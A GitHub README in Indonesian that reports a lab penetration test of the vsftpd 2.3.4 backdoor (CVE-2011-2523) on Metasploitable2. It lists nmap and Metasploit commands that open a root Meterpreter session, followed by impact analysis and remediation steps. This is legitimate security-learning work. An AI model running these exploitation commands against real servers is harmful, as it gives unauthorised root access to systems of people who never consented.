[README.md](https://github.com/user-attachments/files/36856741/README.md)
# vsftpd-2.3.4-metasploitable2
Catatan dan laporan latihan penetrasion pentest
# Laporan Penetration Testing: VSFTPD 2.3.4 Backdoor (CVE-2011-2523)

> ⚠️ **Disclaimer**
> Pengujian ini dilakukan sepenuhnya pada lingkungan lab virtual pribadi (Kali Linux + Metasploitable2 di VirtualBox, jaringan host-only) untuk tujuan pembelajaran keamanan siber. Tidak ada sistem milik pihak ketiga yang diuji, diakses, atau terdampak oleh pengujian ini.

1. Informasi Pengujian

| Item | Detail |
|---|---|
| Jenis Pengujian | Penetration Testing |
| Tanggal Pengujian | 25 Desember 2026 |
| Target IP | `192.168.56.102` (jaringan privat Host-only) |
| Sistem Pengujian | Kali Linux |
| Tools | Nmap, Metasploit Framework |
| Layanan yang Diuji | FTP |
| Port | 21/TCP |
| Software | vsftpd 2.3.4 |
| CVE | CVE-2011-2523 |
| Severity (CVSS v2) | 10.0 (Critical) |
| Lingkungan Pengujian | Lab virtual pribadi |

## 2. Deskripsi Kerentanan

Berdasarkan hasil identifikasi, target dengan alamat IP `192.168.56.102` menjalankan layanan FTP menggunakan **vsftpd versi 2.3.4** pada port 21. Versi ini diketahui memiliki kerentanan backdoor yang berasal dari penyusupan kode berbahaya ke dalam distribusi source code pada tahun 2011.

Kerentanan ini dikenal sebagai **VSFTPD 2.3.4 Backdoor (CVE-2011-2523)**. Backdoor tersebut memungkinkan pihak yang tidak berwenang memperoleh akses ke sistem melalui layanan FTP yang terdampak.

Permasalahan utamanya bukan sekadar penggunaan software versi lama, tetapi juga adanya kode berbahaya yang disisipkan ke dalam distribusi software. Hal ini menunjukkan bahwa keaslian dan integritas software merupakan aspek penting dalam menjaga keamanan server.

Apabila kerentanan berhasil dimanfaatkan, penyerang berpotensi memperoleh akses tidak sah dengan hak istimewa tinggi, sehingga dapat mengancam keamanan seluruh sistem.



## 3. Langkah-Langkah Reproduksi Pengujian

Pengujian dilakukan menggunakan Kali Linux dengan bantuan Nmap dan Metasploit Framework, pada lingkungan lab virtual yang disiapkan khusus untuk pembelajaran keamanan sistem.

### Tahap 1: Identifikasi Layanan (Reconnaissance)

Pemindaian dilakukan menggunakan Nmap untuk mengetahui port yang terbuka serta mengidentifikasi layanan dan versi software yang berjalan pada target.

```bash
nmap -sV -p21 192.168.56.102
```

Hasil pemindaian menunjukkan bahwa port 21/TCP terbuka dan menjalankan layanan FTP dengan versi **vsftpd 2.3.4**.

### Tahap 2: Identifikasi Kerentanan

Setelah versi layanan diketahui, dilakukan pemeriksaan menggunakan Metasploit Framework untuk menemukan modul pengujian yang berkaitan dengan vsftpd 2.3.4.

```bash
msfconsole
search vsftpd
```

Hasil pemeriksaan mengarah pada modul `exploit/unix/ftp/vsftpd_234_backdoor`.

### Tahap 3: Pengujian Keamanan (Exploitation)

```bash
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
set LHOST 192.168.56.101
exploit
```

Hasil pengujian menunjukkan bahwa kerentanan dapat dimanfaatkan dan memberikan sesi Meterpreter ke sistem target.

### Tahap 4: Verifikasi Hak Akses (Post-Exploitation)

Setelah akses berhasil diperoleh, dilakukan pemeriksaan identitas dan tingkat hak akses:

```bash
getuid
shell
whoami
id
```

Berdasarkan hasil pemeriksaan, akses yang diperoleh memiliki hak istimewa **root** dengan **UID 0**.

---

## 4. Bukti dan Hasil Pengujian

Berdasarkan rangkaian pengujian yang dilakukan, diperoleh temuan sebagai berikut:

1. Port 21/TCP pada target teridentifikasi terbuka.
2. Layanan FTP diketahui menggunakan vsftpd versi 2.3.4.
3. Versi software tersebut memiliki riwayat kerentanan backdoor yang dikenal sebagai CVE-2011-2523.
4. Pengujian pada lingkungan lab menunjukkan bahwa kerentanan dapat dimanfaatkan.
5. Pemeriksaan hak akses menunjukkan bahwa akses yang diperoleh memiliki identitas root (`uid=0(root) gid=0(root)`).

**Hasil utama:** Ditemukan kerentanan backdoor pada layanan FTP yang berpotensi memberikan akses tidak sah dengan hak istimewa tertinggi.

---

## 5. Analisis Dampak Kerentanan

Kerentanan ini memiliki dampak serius karena keberhasilan eksploitasi dapat memberikan akses tingkat root kepada pihak yang tidak berwenang.

Dengan hak akses tersebut, penyerang berpotensi membaca file konfigurasi server, mengakses informasi sensitif, mengubah pengaturan sistem, serta menghapus file atau data penting yang digunakan oleh layanan.

Selain itu, akses root dapat disalahgunakan untuk mengubah komponen sistem, mengganggu operasional server, dan memengaruhi ketersediaan layanan bagi pengguna.

Dari sisi keamanan informasi, kerentanan ini berdampak pada tiga aspek utama (CIA Triad):

| Aspek | Dampak |
|---|---|
| **Kerahasiaan** (Confidentiality) | Data dan informasi sensitif yang tersimpan pada server berpotensi diakses oleh pihak yang tidak memiliki izin. |
| **Integritas** (Integrity) | File, konfigurasi, dan komponen sistem berpotensi diubah tanpa persetujuan administrator. |
| **Ketersediaan** (Availability) | Layanan server berpotensi terganggu akibat perubahan atau penghapusan komponen penting. |

Berdasarkan potensi dampaknya, kerentanan ini dikategorikan sebagai **risiko kritis** karena dapat mengancam keseluruhan keamanan sistem.

---

## 6. Rekomendasi Perbaikan

1. **Mengganti software yang terdampak** — hentikan penggunaan distribusi vsftpd 2.3.4 yang terdampak backdoor, ganti dengan versi yang aman, masih didukung, dan diperoleh dari sumber resmi.
2. **Memverifikasi keaslian software** — periksa checksum atau tanda tangan digital resmi setiap file instalasi untuk memastikan tidak ada penyisipan kode berbahaya.
3. **Membatasi akses layanan FTP** — batasi akses hanya untuk IP dan pengguna yang memiliki izin; nonaktifkan layanan yang tidak diperlukan.
4. **Melakukan pemeriksaan keamanan sistem** — audit konfigurasi server, akun pengguna, layanan yang berjalan, serta aktivitas sistem secara berkala.
5. **Melakukan pembaruan secara berkala** — perbarui software dan sistem operasi secara rutin agar kerentanan yang diketahui dapat segera ditangani.
6. **Memantau aktivitas server** — terapkan pencatatan log dan pemantauan aktivitas untuk mendeteksi akses tidak sah dan aktivitas tidak normal.

---

## 7. Kesimpulan

Berdasarkan hasil penetration testing pada target `192.168.56.102`, ditemukan bahwa layanan FTP menggunakan vsftpd versi 2.3.4 yang memiliki kerentanan backdoor CVE-2011-2523.

Pengujian pada lingkungan lab membuktikan bahwa kerentanan tersebut dapat dimanfaatkan untuk memperoleh akses tidak sah ke sistem dengan hak istimewa root.

Kondisi ini menunjukkan bahwa penggunaan software yang telah disusupi dapat menimbulkan risiko keamanan yang sangat serius, terutama apabila layanan tersebut dapat diakses tanpa pengamanan yang memadai.

Oleh karena itu, administrator disarankan untuk segera mengganti software yang terdampak, memastikan keaslian sumber instalasi, membatasi akses layanan, serta melakukan pemeriksaan keamanan secara berkala.

---

### Tools & References

- [Nmap](https://nmap.org/)
- [Metasploit Framework](https://www.metasploit.com/)
- [CVE-2011-2523 Detail](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)
- [Metasploitable2](https://sourceforge.net/projects/metasploitable/)

---

*Laporan ini dibuat sebagai bagian dari latihan mandiri penetration testing di lingkungan lab pribadi.*

`#pentest` `#CVE-2011-2523` `#metasploitable2` `#ethicalhacking` `#learning`
